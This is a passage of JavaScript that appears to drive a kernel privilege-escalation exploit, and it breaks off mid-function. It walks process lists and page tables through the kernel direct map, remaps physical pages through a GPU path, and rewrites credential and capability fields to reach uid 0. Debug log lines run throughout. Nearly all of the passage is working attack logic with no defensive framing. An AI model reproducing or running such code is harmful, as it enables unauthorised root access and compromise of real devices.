    p738Sync('P738H', `cred=0x${q.cred.toString(16)}|uidV=${uidV}|ruidV=${ruidV}|svuidV=${svuidV}|refV=${refV}|gidV=${gidV}|crossVal=0x${(crossVal >>> 0).toString(16)}|capsLo=0x${(capsLo >>> 0).toString(16)}|capsHi=0x${(capsHi >>> 0).toString(16)}|preCred=0x${(preCred >>> 0).toString(16)}|cross67=0x${(cross67 >>> 0).toString(16)}|altUid=${altUid}|svuid48=${svuid48}|cap62=${cap62r}|capHiSet=0x${(capHiSet >>> 0).toString(16)}|fchmodGid=${fchmodGid}|setgid=${sg}|gid1=${gid1}|egid1=${egid1}|fchmodSvuid=${fchmodSvuid}|seteuid=${se}|uid1=${uid1}|euid1=${euid1}|setuid=${su}|uid2=${uid2}|euid2=${euid2}|gid2=${gid2}|egid2=${egid2}|rootOk=${q.rootOk ? 1 : 0}|err=${err}`);
    return false;
  }
  if (R === 19) {
    const err = p738ReadErrno(v, q);
    const okCond = (q.exploitReady && q.readSafe && q.hitFd >= 0 && q.hitFd + 43 <= q.lastDup && q.twentyTwo);
    if (!okCond) {
      q.phase = (q.exploitReady ? 'restore' : 'cleanup');
      p738Sync('P738L', `fail=cond|ready=${q.exploitReady ? 1 : 0}|readSafe=${q.readSafe ? 1 : 0}|hit=${q.hitFd}|lastDup=${q.lastDup}|twentyTwo=${q.twentyTwo ? 1 : 0}|phase=${q.phase}|err=${err}`);
      return false;
    }
    let pre = [];
    try {
      const b = read_memory(q.drOut, 56, 'P738ST');
      for (let i = 0; i < 14; i++) pre.push(p738U32(b, i * 4) >>> 0);
    } catch (e) { pre = new Array(14).fill(-1); }
    const mk64 = (lo, hi) => ((lo >= 0 && hi >= 0) ? (BigInt(lo >>> 0) | (BigInt(hi >>> 0) << 32n)) : 0n);
    const mask = mk64(pre[0], pre[1]), phash = mk64(pre[2], pre[3]);
    const d1 = pre[4] >>> 0, d2 = pre[5] >>> 0;
    const dm = BigInt.asUintN(64, 0xffff800000000000n | (BigInt(d1) << 39n) | (BigInt(d2) << 30n));
    const preSf = mk64(pre[6], pre[7]), preT = mk64(pre[8], pre[9]), preQa = mk64(pre[10], pre[11]), preUt = mk64(pre[12], pre[13]);
    const newSf = BigInt.asUintN(64, preSf | 0x14n);
    const newT = BigInt.asUintN(64, (preT & ~0xff00n) | 0x8200n);
    const newQa = BigInt.asUintN(64, preQa | (0x103n << 8n));
    const newUt = BigInt.asUintN(64, preUt | (1n << 32n));
    const pidBig = BigInt(Math.abs(q.pid >>> 0));
    const bucket = BigInt.asUintN(64, phash + ((BigInt(q.pid >>> 0) & mask) * 8n));
    q.pidMask = mask; q.pidHash = phash; q.dmap1 = d1; q.dmap2 = d2; q.dmapBase = dm;
    q.flagsPre = [preSf, preT, preQa, preUt];
    q.flagsNew = [newSf, newT, newQa, newUt];
    q.bucketAddr = bucket; q.phase = (q.pid > 0 && q.hitFd >= 0 ? 'walk' : 'restore');
    q.walkStep = 'bucket'; q.dynAddr = bucket; q.walkLabel = 'S'; q.walkVA = q.dbgS;
    const h64 = (x) => '0x' + BigInt.asUintN(64, x).toString(16).padStart(16, '0');
    p738Sync('P738L', `pid=${q.pid}|mask=${h64(mask)}|hash=${h64(phash)}|d1=${d1}|d2=${d2}|dmap=${h64(dm)}|bucket=${h64(bucket)}|preSf=${h64(preSf)}|preT=${h64(preT)}|preQa=${h64(preQa)}|preUt=${h64(preUt)}|newSf=${h64(newSf)}|newT=${h64(newT)}|newQa=${h64(newQa)}|newUt=${h64(newUt)}|phase=${q.phase}|err=${err}`);
    return false;
  }
  if (R >= 20) {
    const ph = q.lastPhase;
    if (ph === 'walk') {
      let b = null;
      try { b = read_memory(q.drOut, 16, 'P738DYN'); } catch (e) {}
      const lo = b ? p738U64(b, 0) : 0n, hi = b ? p738U64(b, 8) : 0n;
      const h64 = (x) => '0x' + BigInt.asUintN(64, x).toString(16).padStart(16, '0');
      const canon = (x) => x >= 0xffff800000000000n && x <= 0xffffffffffffffffn;
      let step = q.walkStep;
      if (step === 'bucket') {
        q.curProc = lo; q.procTries = 0;
        if (canon(lo)) { q.walkStep = 'proc'; q.dynAddr = lo + 0xb8n; }
        else { q.phase = 'restore'; }
        p738Sync('P738W', `step=bucket|val=${h64(lo)}|phase=${q.phase}`);
      } else if (step === 'proc') {
        const pidRead = Number((lo >> 32n) & 0xffffffffn);
        const next = hi;
        q.procTries++;
        if (pidRead === q.pid) { q.walkStep = 'vmspace'; q.dynAddr = q.curProc + 0x200n; }
        else if (canon(next) && q.procTries < 12) { q.curProc = next; q.dynAddr = next + 0xb8n; }
        else { q.phase = 'restore'; }
        p738Sync('P738W', `step=proc|try=${q.procTries}|proc=${h64(q.curProc)}|pidRead=${pidRead}|next=${h64(next)}|stepNext=${q.walkStep}|phase=${q.phase}`);
      } else if (step === 'vmspace') {
        q.vmspace = lo;
        if (canon(lo)) { q.pmap = BigInt.asUintN(64, lo + 0x2e8n); q.walkStep = 'pml4ptr'; q.dynAddr = BigInt.asUintN(64, q.pmap + 0x20n); } else q.phase = 'restore';
        p738Sync('P738W', `step=vmspace|proc=${h64(q.curProc)}|vm=${h64(lo)}|pmap=${h64(q.pmap)}|pml4ptrAddr=${h64(q.dynAddr)}|phase=${q.phase}`);
      } else if (step === 'pmap') {
        q.pmap = lo;
        if (canon(lo)) { q.walkStep = 'pml4ptr'; q.dynAddr = lo + 0x20n; } else q.phase = 'restore';
        p738Sync('P738W', `step=pmap|vm=${h64(q.vmspace)}|pmap=${h64(lo)}|phase=${q.phase}`);
      } else if (step === 'pml4ptr') {
        q.pml4 = lo;
        const S = q.walkVA;
        q.idx = { pml4: Number((S >> 39n) & 0x1ffn), pdpt: Number((S >> 30n) & 0x1ffn), pd: Number((S >> 21n) & 0x1ffn), pt: Number((S >> 12n) & 0x1ffn) };
        if (canon(lo)) { q.walkStep = 'pml4e'; q.dynAddr = lo + BigInt(q.idx.pml4 * 8); } else q.phase = 'restore';
        p738Sync('P738W', `step=pml4ptr|pmap=${h64(q.pmap)}|pml4=${h64(lo)}|idx=${q.idx.pml4},${q.idx.pdpt},${q.idx.pd},${q.idx.pt}|phase=${q.phase}`);
      } else if (step === 'pml4e') {
        q.pml4e = lo;
        const entry = lo;
        if ((entry & 1n) !== 0n) {
          const table = entry & 0x000ffffffffff000n;
          q.walkStep = 'pdpte'; q.dynAddr = BigInt.asUintN(64, q.dmapBase + table + BigInt(q.idx.pdpt * 8));
        } else q.phase = 'restore';
        p738Sync('P738W', `step=pml4e|val=${h64(lo)}|dyn=${h64(q.dynAddr)}|phase=${q.phase}`);
      } else if (step === 'pdpte') {
        q.pdpte = lo;
        const entry = lo;
        if ((entry & 1n) === 0n) { q.phase = 'restore'; }
        else if ((entry & 0x80n) !== 0n) {
          const phys = BigInt.asUintN(64, (entry & 0x000fffffc0000000n) | (q.walkVA & 0x3fffffffn));
          p738RecordLeaf(q, entry, 1, q.dynAddr, phys);
        } else {
          const table = entry & 0x000ffffffffff000n;
          q.walkStep = 'pde'; q.dynAddr = BigInt.asUintN(64, q.dmapBase + table + BigInt(q.idx.pd * 8));
        }
        p738Sync('P738W', `step=pdpte|val=${h64(lo)}|ps=${(entry & 0x80n) ? 1 : 0}|phys=${h64(q.physByte)}|alias=${h64(q.dmapAlias)}|dyn=${h64(q.dynAddr)}|phase=${q.phase}`);
      } else if (step === 'pde') {
        q.pde = lo;
        const entry = lo;
        if ((entry & 1n) === 0n) { q.phase = 'restore'; }
        else if ((entry & 0x80n) !== 0n) {
          const phys = BigInt.asUintN(64, (entry & 0x000fffffffe00000n) | (q.walkVA & 0x1fffffn));
          p738RecordLeaf(q, entry, 2, q.dynAddr, phys);
        } else {
          const table = entry & 0x000ffffffffff000n;
          q.walkStep = 'pte'; q.dynAddr = BigInt.asUintN(64, q.dmapBase + table + BigInt(q.idx.pt * 8));
        }
        p738Sync('P738W', `step=pde|val=${h64(lo)}|ps=${(entry & 0x80n) ? 1 : 0}|phys=${h64(q.physByte)}|alias=${h64(q.dmapAlias)}|dyn=${h64(q.dynAddr)}|phase=${q.phase}`);
      } else if (step === 'pte') {
        q.pte = lo;
        const entry = lo;
        if ((entry & 1n) !== 0n) {
          const phys = BigInt.asUintN(64, (entry & 0x000ffffffffff000n) | (q.walkVA & 0xfffn));
          p738RecordLeaf(q, entry, 3, q.dynAddr, phys);
        } else q.phase = 'restore';
        p738Sync('P738W', `step=pte|val=${h64(lo)}|phys=${h64(q.physByte)}|alias=${h64(q.dmapAlias)}|phase=${q.phase}`);
      } else if (step === 'alias_check') {
        const ok = q.pageOk && lo === q.flagsPre[0] && hi === q.flagsPre[1];
        q.aliasOk = ok;
        if (ok) p738StartWalk(q, 'alias', q.dmapAlias); else q.phase = 'restore';
        p738Sync('P738P', `alias=${h64(q.dmapAlias)}|phys=${h64(q.physByte)}|lo=${h64(lo)}|hi=${h64(hi)}|expLo=${h64(q.flagsPre[0])}|expHi=${h64(q.flagsPre[1])}|aliasOk=${ok ? 1 : 0}|phase=${q.phase}|next=${q.walkLabel}:${q.walkStep}`);
      } else {
        q.phase = 'restore';
        p738Sync('P738W', `step=unknown:${step}|phase=${q.phase}`);
      }
      return false;
    }
    if (ph === 'vmid_walk') {
      const err = p738ReadErrno(v, q);
      let b = null;
      try { b = read_memory(q.drOut, 16, 'P738VW'); } catch (e) {}
      const lo = b ? p738U64(b, 0) : 0n, hi = b ? p738U64(b, 8) : 0n;
      const h64 = (x) => '0x' + BigInt.asUintN(64, x).toString(16).padStart(16, '0');
      const isKptr = (x) => x >= 0xffff800000000000n && x <= 0xffffffffffffffffn;
      const goodPhys = (x) => x > 0n && x < 0x1000000000n;
      const step = q.vstep;
      if (step === 'vmid') {
        let vmid = -1;
        if (b) { const u = p738U32(b, 0x0c); vmid = u > 0x7fffffff ? u - 0x100000000 : u; }
        q.vmid = vmid;
        if (vmid >= 1 && vmid <= 14) {
          q.vmidRec = BigInt.asUintN(64, 0xffffffff83dea570n + q.slide + BigInt(vmid) * 0x100n);
          q.vstep = 'rec'; q.dynAddr = BigInt.asUintN(64, q.vmidRec + 0x30n);
        } else { q.phase = 'remap_write'; }
        p738Sync('P738V1', `vmid=${vmid}|rec=${h64(q.vmidRec)}|step=${q.vstep}|phase=${q.phase}|err=${err}`);
      } else if (step === 'rec') {
        const root = hi;
        if (isKptr(root)) {
          q.vmidRoot = root;
          const idx39 = Number((BigInt(P738_COPY) >> 39n) & 0x1ffn);
          q.dynAddr = BigInt.asUintN(64, root + BigInt(idx39 * 8));
          q.vstep = 'root';
        } else q.phase = 'remap_write';
        p738Sync('P738V2', `rec=${h64(q.vmidRec)}|paField=${h64(lo)}|root=${h64(root)}|step=${q.vstep}|phase=${q.phase}|err=${err}`);
      } else if (step === 'root') {
        q.vmRootEnt = lo;
        const phys = lo & 0x0000ffffffffffc0n;
        if ((lo & 1n) !== 0n && goodPhys(phys)) {
          const child = BigInt.asUintN(64, q.dmapBase + phys);
          const idx30 = Number((BigInt(P738_COPY) >> 30n) & 0x1ffn);
          q.dynAddr = BigInt.asUintN(64, child + BigInt(idx30 * 8));
          q.vstep = 'pdp';
        } else q.phase = 'remap_write';
        p738Sync('P738V3', `rootEnt=${h64(lo)}|hi=${h64(hi)}|phys=${h64(phys)}|step=${q.vstep}|phase=${q.phase}|err=${err}`);
      } else if (step === 'pdp') {
        q.vmPdpEnt = lo;
        const phys = lo & 0x0000ffffffffffc0n;
        if ((lo & 1n) !== 0n && goodPhys(phys)) {
          const child = BigInt.asUintN(64, q.dmapBase + phys);
          const idx21 = Number((BigInt(P738_COPY) >> 21n) & 0x1ffn);
          q.dynAddr = BigInt.asUintN(64, child + BigInt(idx21 * 8));
          q.vstep = 'pd';
        } else q.phase = 'remap_write';
        p738Sync('P738V4', `pdpEnt=${h64(lo)}|hi=${h64(hi)}|phys=${h64(phys)}|step=${q.vstep}|phase=${q.phase}|err=${err}`);
      } else if (step === 'pd') {
        q.vmPdEnt = lo;
        const phys = lo & 0x0000ffffffffffc0n;
        if ((lo & 1n) !== 0n && goodPhys(phys)) {
          const child = BigInt.asUintN(64, q.dmapBase + phys);
          const idx8k = Number((BigInt(P738_COPY) >> 13n) & 0xffn);
          q.dynAddr = BigInt.asUintN(64, child + 0x800n + BigInt(idx8k * 8));
          q.vstep = 'leaf';
          p738Sync('P738V5', `pdEnt=${h64(lo)}|hi=${h64(hi)}|phys=${h64(phys)}|idx8k=${idx8k}|dyn=${h64(q.dynAddr)}|kind=8k|step=${q.vstep}|err=${err}`);
        } else {
          q.phase = 'remap_write';
          p738Sync('P738V5', `pdEnt=${h64(lo)}|hi=${h64(hi)}|phys=${h64(phys)}|kind=other|step=${q.vstep}|phase=${q.phase}|err=${err}`);
        }
      } else if (step === 'leaf') {
        const entry = lo;
        const pMask = 0xfffffff000n;
        const sPhys = q.pteSVal & pMask;
        const newLeaf = BigInt.asUintN(64, (entry & (0xffffffffffffffffn ^ pMask)) | sPhys);
        q.vmidLeafAddr = q.dynAddr; q.vmidLeafVal = entry; q.vmidNewLeaf = newLeaf;
        if ((entry & 1n) !== 0n && sPhys !== 0n) q.phase = 'vmid_patch'; else q.phase = 'remap_write';
        p738Sync('P738V6', `leafAddr=${h64(q.vmidLeafAddr)}|leaf=${h64(entry)}|hi=${h64(hi)}|sPhys=${h64(sPhys)}|newLeaf=${h64(newLeaf)}|step=${q.vstep}|phase=${q.phase}|err=${err}`);
      } else {
        q.phase = 'remap_write';
        p738Sync('P738VX', `step=unknown:${step}|phase=${q.phase}|err=${err}`);
      }
      return false;
    }
    if (ph === 'vmid_patch') {
      const err = p738ReadErrno(v, q);
      const mr = rv('vpMap');
      q.vmidPatchRet = mr; q.gpuMapRet = mr;
      q.phase = (mr === 0 ? 'gpu_copy' : 'remap_write');
      const h64 = (x) => '0x' + BigInt.asUintN(64, x).toString(16).padStart(16, '0');
      p738Sync('P738VP', `leafAddr=${h64(q.vmidLeafAddr)}|leaf=${h64(q.vmidLeafVal)}|newLeaf=${h64(q.vmidNewLeaf)}|ret=${mr}|phase=${q.phase}|err=${err}`);
      return false;
    }
    if (ph === 'gpu_setpte') {
      const err = p738ReadErrno(v, q);
      const mr = rv('gsMap');
      q.gpuMapRet = mr;
      q.phase = (mr === 0 ? 'gpu_copy' : 'remap_write');
      const h64 = (x) => '0x' + BigInt.asUintN(64, x).toString(16).padStart(16, '0');
      p738Sync('P738GS', `copyPTEAddr=${h64(q.copyPTEAddr)}|copyLeaf=${h64(q.copyLeafVal)}|newPteGpu=${h64(q.newPteGpu)}|mapRet=${mr}|phase=${q.phase}|err=${err}`);
      return false;
    }
    if (ph === 'gpu_copy') {
      const err = p738ReadErrno(v, q);
      let post = [];
      try {
        const b = read_memory(q.drOut, 32, 'P738POST');
        post.push(p738U64(b, 0), p738U64(b, 8), p738U64(b, 16), p738U64(b, 24));
      } catch (e) { post = [0n, 0n, 0n, 0n]; }
      q.flagsPost = post;
      const match = (q.flagsNew.length === 4 && post[0] === q.flagsNew[0] && post[1] === q.flagsNew[1] && post[2] === q.flagsNew[2] && post[3] === q.flagsNew[3]);
      const restRet = rv('gcRest'), xw = rv('gcXW'), xr = rv('gcXR'), cw = rv('gcCmdW'), cr = rv('gcCmdR'), sub = rv('gcSubmit'), slp = rv('gcSleep');
      q.gpuDirectOk = !!match;
      q.writeRet = (q.gpuMapRet === 0 && restRet === 0 && xw === 0x1000 && xr === 0x1000) ? [0, 0, 0, 0] : [q.gpuMapRet, restRet, xw, xr];
      q.phase = match ? (p738JitEligible(q) ? 'jit_cred' : 'verify') : 'remap_write';
      const h64 = (x) => '0x' + BigInt.asUintN(64, x).toString(16).padStart(16, '0');
      p738Sync('P738G2', `ret=${q.gpuMapRet},${restRet},${xw},${xr},${cw},${cr},${sub},${slp}|postSf=${h64(post[0])}|postT=${h64(post[1])}|postQa=${h64(post[2])}|postUt=${h64(post[3])}|newSf=${h64(q.flagsNew[0])}|newT=${h64(q.flagsNew[1])}|newQa=${h64(q.flagsNew[2])}|newUt=${h64(q.flagsNew[3])}|match=${match ? 1 : 0}|phase=${q.phase}|err=${err}`);
      return false;
    }
    if (ph === 'remap_read') {
      const err = p738ReadErrno(v, q);
      const mapRet = rv('raMap'), restRet = rv('raRest'), mp1 = rv('raMp1'), mp2 = rv('raMp2');
      const xw = rv('raXW'), yr = rv('raYRd');
      let b = null;
      try { b = read_buffer(q.sPage, 0x1000); } catch (e) {}
      let sf = 0n, t = 0n, qa = 0n, ut = 0n;
      if (b && b.length >= 0x1000) {
        sf = p738U64(b, 0x64); t = p738U64(b, 0x6c); qa = p738U64(b, 0x88); ut = p738U64(b, 0xec);
      }
      const ok = (b && b.length >= 0x1000 && sf === q.flagsPre[0] && t === q.flagsPre[1] && qa === q.flagsPre[2] && ut === q.flagsPre[3]);
      q.pageCopyOk = !!ok;
      if (ok) {
        const np = new Uint8Array(0x1000); np.set(b, 0);
        p738PutU64(np, 0x64, q.flagsNew[0]);
        p738PutU64(np, 0x6c, q.flagsNew[1]);
        p738PutU64(np, 0x88, q.flagsNew[2]);
        p738PutU64(np, 0xec, q.flagsNew[3]);
        write_buffer(q.sPage, np);
      }
      q.remapRet = [mapRet, restRet, mp1, mp2, xw, yr];
      q.writeRet = [0, 0, 0, 0];
      if (ok) { q.vstep = 'vmid'; q.dynAddr = BigInt.asUintN(64, q.vmspace + 0x1e0n); }
      q.phase = ok ? 'vmid_walk' : 'restore';
      const h64 = (x) => '0x' + BigInt.asUintN(64, x).toString(16).padStart(16, '0');
      p738Sync('P738RA', `copyPTEAddr=${h64(q.copyPTEAddr)}|copyLeaf=${h64(q.copyLeafVal)}|copyPhys=${h64(q.copyPhys)}|newPteTest=${h64(q.newPteTest)}|ret=${mapRet},${restRet},${mp1},${mp2},${xw},${yr}|sf=${h64(sf)}|t=${h64(t)}|qa=${h64(qa)}|ut=${h64(ut)}|expSf=${h64(q.flagsPre[0])}|expT=${h64(q.flagsPre[1])}|expQa=${h64(q.flagsPre[2])}|expUt=${h64(q.flagsPre[3])}|copyOk=${ok ? 1 : 0}|phase=${q.phase}|err=${err}`);
      return false;
    }
    if (ph === 'remap_write' || ph === 'thrash_more') {
      const err = p738ReadErrno(v, q);
      let post = [];
      try {
        const b = read_memory(q.drOut, 32, 'P738POST');
        post.push(p738U64(b, 0), p738U64(b, 8), p738U64(b, 16), p738U64(b, 24));
      } catch (e) { post = [0n, 0n, 0n, 0n]; }
      q.flagsPost = post;
      const match = (q.flagsNew.length === 4 && post[0] === q.flagsNew[0] && post[1] === q.flagsNew[1] && post[2] === q.flagsNew[2] && post[3] === q.flagsNew[3]);
      const h64 = (x) => '0x' + BigInt.asUintN(64, x).toString(16).padStart(16, '0');
      if (ph === 'remap_write') {
        const mapRet = rv('rbMap'), mapBig = rv('rbMapBig'), thr = rv('rbThrash'), wrPage = rv('rwR1'), w1 = rv('rwW1');
        q.writeRet = (mapRet === 0 && wrPage === 0x1000 && w1 === 0x1000) ? [0, 0, 0, 0] : [mapRet, wrPage, w1, 1];
        p738Sync('P738RB', `pteSAddr=${h64(q.pteSAddr)}|newPteS=${h64(q.newPteS)}|ret=${mapRet},${wrPage},${w1},${mapBig},${thr}|postSf=${h64(post[0])}|postT=${h64(post[1])}|postQa=${h64(post[2])}|postUt=${h64(post[3])}|newSf=${h64(q.flagsNew[0])}|newT=${h64(q.flagsNew[1])}|newQa=${h64(q.flagsNew[2])}|newUt=${h64(q.flagsNew[3])}|match=${match ? 1 : 0}|phase=${match ? (p738JitEligible(q) ? 'jit_cred' : 'verify') : (q.thrashTries < 3 ? 'thrash_more' : 'verify')}|err=${err}`);
        if (match) q.phase = p738JitEligible(q) ? 'jit_cred' : 'verify';
        else if (q.thrashTries < 3) { q.thrashTries++; q.phase = 'thrash_more'; }
        else q.phase = 'verify';
      } else {
        const thr = rv('tmThrash');
        p738Sync('P738B2', `thr=${thr}|postSf=${h64(post[0])}|postT=${h64(post[1])}|postQa=${h64(post[2])}|postUt=${h64(post[3])}|newSf=${h64(q.flagsNew[0])}|newT=${h64(q.flagsNew[1])}|newQa=${h64(q.flagsNew[2])}|newUt=${h64(q.flagsNew[3])}|match=${match ? 1 : 0}|tries=${q.thrashTries}|err=${err}`);
        if (match) q.phase = p738JitEligible(q) ? 'jit_cred' : 'verify';
        else if (q.thrashTries < 3) { q.thrashTries++; q.phase = 'thrash_more'; }
        else q.phase = 'verify';
      }
      return false;
    }
    if (ph === 'write') {
      const err = p738ReadErrno(v, q);
      const r = [rv('wr0'), rv('wr1'), rv('wr2'), rv('wr3')];
      q.writeRet = r;
      q.phase = p738JitEligible(q) ? 'jit_cred' : 'verify';
      p738Sync('P738M', `ret=${r.join(',')}|alias=${q.dmapAlias.toString(16)}|phase=${q.phase}|err=${err}`);
      return false;
    }
    if (ph === 'read_copypte') {
      const err = p738ReadErrno(v, q);
      let b = null;
      try { b = read_memory(q.drOut, 16, 'P738CP'); } catch (e) {}
      const cp = b ? p738U64(b, 0) : 0n;
      q.copyLeafVal = cp;
      q.copyPhys = cp & 0x000ffffffffff000n;
      q.copyOk = (cp !== 0n && (cp & 1n) !== 0n && q.copyPhys !== 0n);
      const h64 = (x) => '0x' + BigInt.asUintN(64, x).toString(16).padStart(16, '0');
      if (q.copyOk) {
        const flags = q.pteSVal & 0xfff0000000000fffn;
        q.newPteTest = BigInt.asUintN(64, flags | (q.pteSVal & 0x000ffffffffff000n) | 0x4n);
        q.newPteS = BigInt.asUintN(64, flags | q.copyPhys);
        q.phase = 'testwrite';
      } else {
        q.phase = 'restore';
      }
      p738Sync('P738CP', `addr=${h64(q.copyPTEAddr)}|leaf=${h64(cp)}|phys=${h64(q.copyPhys)}|ok=${q.copyOk ? 1 : 0}|newPteTest=${h64(q.newPteTest)}|newPteS=${h64(q.newPteS)}|phase=${q.phase}|err=${err}`);
      return false;
    }
    if (ph === 'testwrite') {
      const err = p738ReadErrno(v, q);
      let val = -1;
      try { const b = read_memory(q.drOut, 4, 'P738TR'); val = p738U32(b, 0) >>> 0; } catch (e) {}
      q.testRead = val;
      const ok = (val === 0x11223344);
      q.testOk = ok;
      q.phase = ok ? 'remap_read' : 'restore';
      p738Sync('P738T', `testVA=0x${q.testVA.toString(16)}|testAlias=0x${q.testAlias.toString(16)}|leaf=0x${BigInt.asUintN(64,q.testLeafVal).toString(16)}|lvl=${q.testLevel}|addr=0x${BigInt.asUintN(64,q.testLeafAddr).toString(16)}|copyPTEAddr=0x${BigInt.asUintN(64,q.copyPTEAddr).toString(16)}|copyLeaf=0x${BigInt.asUintN(64,q.copyLeafVal).toString(16)}|copyOk=${q.copyOk ? 1 : 0}|read=0x${(val>>>0).toString(16)}|ok=${ok ? 1 : 0}|phase=${q.phase}|err=${err}`);
      return false;
    }
    if (ph === 'probe_fds') {
      const err = p738ReadErrno(v, q);
      const r = [rv('pfd0'), rv('pfd1'), rv('pfd2'), rv('pfd3')];
      q.probeFdRet = r;
      const h64 = (x) => '0x' + BigInt.asUintN(64, x).toString(16).padStart(16, '0');
      const rw = (x) => ((x & 2n) !== 0n ? 1 : 0);
      const fok = (r[0] === q.wantFake && r[1] === q.wantFake && r[2] === q.wantFake && r[3] === q.wantFake);
      p738Sync('P738D', `dmap=${h64(q.dmapBase)}|alias=${h64(q.dmapAlias)}|pteS=${h64(q.pteSVal)}|pteSRW=${rw(q.pteSVal)}|pteSAddr=${h64(q.pteSAddr)}|pteSLvl=${q.pteSLevel}|aliasLeaf=${h64(q.aliasLeafVal)}|aliasRW=${rw(q.aliasLeafVal)}|aliasAddr=${h64(q.aliasLeafAddr)}|aliasLvl=${q.aliasLeafLevel}|ptePageLeaf=${h64(q.ptePageLeafVal)}|ptePageRW=${rw(q.ptePageLeafVal)}|ptePageAddr=${h64(q.ptePageLeafAddr)}|ptePageLvl=${q.ptePageLevel}|pfd=${r.join(',')}|pfdFake=${fok ? 1 : 0}|want=${q.wantFake}|err=${err}`);
      q.phase = 'restore';
      return false;
    }
    if (ph === 'verify' || ph === 'restore') {
      const err = p738ReadErrno(v, q);
      const uidR = rv('uidR2'), euidR = rv('euidR2'), gidR = rv('gidR2'), egidR = rv('egidR2');
      q.uidR2 = uidR; q.euidR2 = euidR; q.gidR2 = gidR; q.egidR2 = egidR;
      const rs = rv('rSeek'), rw = rv('rW'), rs2 = rv('rSeek2'), rr = rv('rR');
      const rcw = rv('rCmdW'), rcr = rv('rCmdR'), rsub = rv('rSubmit'), rslp = rv('rSleep');
      const restoreOk = (rs === 0 && rw === P738_SZ && rs2 === 0 && rr === P738_SZ && rcw === 0x1c && rcr === 0x1c && rsub === 0 && rslp === 0);
      q.dbgRootFinal = (q.rootOk && uidR === 0 && euidR === 0 && gidR === 0 && egidR === 0);
      if (ph === 'verify') {
        let post = [];
        try {
          const b = read_memory(q.drOut, 32, 'P738POST');
          post.push(p738U64(b, 0), p738U64(b, 8), p738U64(b, 16), p738U64(b, 24));
        } catch (e) { post = [0n, 0n, 0n, 0n]; }
        q.flagsPost = post;
        const match = (q.flagsNew.length === 4 && post[0] === q.flagsNew[0] && post[1] === q.flagsNew[1] && post[2] === q.flagsNew[2] && post[3] === q.flagsNew[3]);
        const wrOk = (q.writeRet.length === 4 && q.writeRet.every((x) => x === 0));
        q.verifyOk = match && wrOk;
        const h64 = (x) => '0x' + BigInt.asUintN(64, x).toString(16).padStart(16, '0');
        p738Sync('P738K', `alias=${h64(q.dmapAlias)}|postSf=${h64(post[0])}|postT=${h64(post[1])}|postQa=${h64(post[2])}|postUt=${h64(post[3])}|newSf=${h64(q.flagsNew[0])}|newT=${h64(q.flagsNew[1])}|newQa=${h64(q.flagsNew[2])}|newUt=${h64(q.flagsNew[3])}|readMatch=${match ? 1 : 0}|wrRet=${q.writeRet.join(',')}|restore=${rs},${rw},${rs2},${rr},${rcw},${rcr},${rsub},${rslp}|restoreOk=${restoreOk ? 1 : 0}|uidR=${uidR}|euidR=${euidR}|gidR=${gidR}|egidR=${egidR}|rootFinal=${q.dbgRootFinal ? 1 : 0}|verifyOk=${q.verifyOk ? 1 : 0}|err=${err}`);
      } else {
        p738Sync('P738R', `alias=${q.dmapAlias.toString(16)}|restore=${rs},${rw},${rs2},${rr},${rcw},${rcr},${rsub},${rslp}|restoreOk=${restoreOk ? 1 : 0}|uidR=${uidR}|euidR=${euidR}|gidR=${gidR}|egidR=${egidR}|rootFinal=${q.dbgRootFinal ? 1 : 0}|err=${err}`);
      }
      q.phase = 'cleanup';
      return false;
    }
    if (ph === 'jit_cred') {
      const err = p738ReadErrno(v, q);
      let lo = -1, hi = -1;
      try { const b = read_memory(q.out1, 4, 'P738JCLO'); lo = p738U32(b, 0); } catch (e) {}
      try { const b = read_memory(q.out2, 4, 'P738JCHI'); hi = p738U32(b, 0); } catch (e) {}
      q.liveCredLo = lo; q.liveCredHi = hi;
      const lc = (lo >= 0 && hi >= 0) ? (BigInt(lo >>> 0) | (BigInt(hi >>> 0) << 32n)) : 0n;
      q.liveCred = lc;
      q.liveCredOk = (lo >= 0 && hi >= 0 && lc >= 0xffff800000000000n && lc < 0xffffffffffffffffn && (lc & 7n) === 0n);
      q.phase = q.liveCredOk ? 'jit_read' : 'verify';
      p738Sync('P738J0', `proc=0x${q.curProc.toString(16)}|pucredAt=0x${BigInt.asUintN(64, q.curProc + 0x40n).toString(16)}|liveCred=0x${lc.toString(16)}|oldCred=0x${q.cred.toString(16)}|same=${(lc === q.cred && lc !== 0n) ? 1 : 0}|rd=${rv('jcLo')},${rv('jcHi')}|ok=${q.liveCredOk ? 1 : 0}|phase=${q.phase}|err=${err}`);
      return false;
    }
    if (ph === 'jit_read') {
      const err = p738ReadErrno(v, q);
      let c1lo = -1, c1hi = -1, a80 = -1, a84 = -1, a88 = -1, a82 = -1;
      try { const b = read_memory(q.out1, 4, 'P738JC1L'); c1lo = p738U32(b, 0); } catch (e) {}
      try { const b = read_memory(q.out2, 4, 'P738JC1H'); c1hi = p738U32(b, 0); } catch (e) {}
      try { const b = read_memory(q.out3, 4, 'P738JA80'); a80 = p738U32(b, 0); } catch (e) {}
      try { const b = read_memory(q.out4, 4, 'P738JA84'); a84 = p738U32(b, 0); } catch (e) {}
      try { const b = read_memory(q.out5, 4, 'P738JA88'); a88 = p738U32(b, 0); } catch (e) {}
      try { const b = read_memory(q.out6, 4, 'P738JA82'); a82 = p738U32(b, 0); } catch (e) {}
      q.jitC1Lo = c1lo >>> 0; q.jitC1Hi = c1hi >>> 0; q.jitA80 = a80 >>> 0; q.jitA84 = a84 >>> 0; q.jitA88 = a88 >>> 0; q.jitA82raw = a82 >>> 0;
      const rds = [rv('jrC1Lo'), rv('jrC1Hi'), rv('jrA80'), rv('jrA84'), rv('jrA88'), rv('jrA82')];
      q.jitReadOk = (rds.every((x) => x === 0) && c1lo >= 0 && c1hi >= 0 && a80 >= 0 && a84 >= 0 && a88 >= 0 && a82 >= 0);
      q.phase = q.jitReadOk ? 'jit_write' : 'verify';
      const hx = (x, n) => (x >>> 0).toString(16).padStart(n, '0');
      p738Sync('P738J1', `cred=0x${q.liveCred.toString(16)}|c1=0x${hx(c1hi, 8)}${hx(c1lo, 8)}|a80=0x${hx(a80, 8)}|a84=0x${hx(a84, 8)}|a88=0x${hx(a88, 8)}|a82=0x${hx(a82, 8)}|rd=${rds.join(',')}|ok=${q.jitReadOk ? 1 : 0}|phase=${q.phase}|err=${err}`);
      return false;
    }
    if (ph === 'jit_write') {
      const err = p738ReadErrno(v, q);
      let hb = -1, a82b = -1, lb = -1;
      try { const b = read_memory(q.out1, 4, 'P738JWRL'); lb = p738U32(b, 0); } catch (e) {}
      try { const b = read_memory(q.out2, 4, 'P738JWRH'); hb = p738U32(b, 0); } catch (e) {}
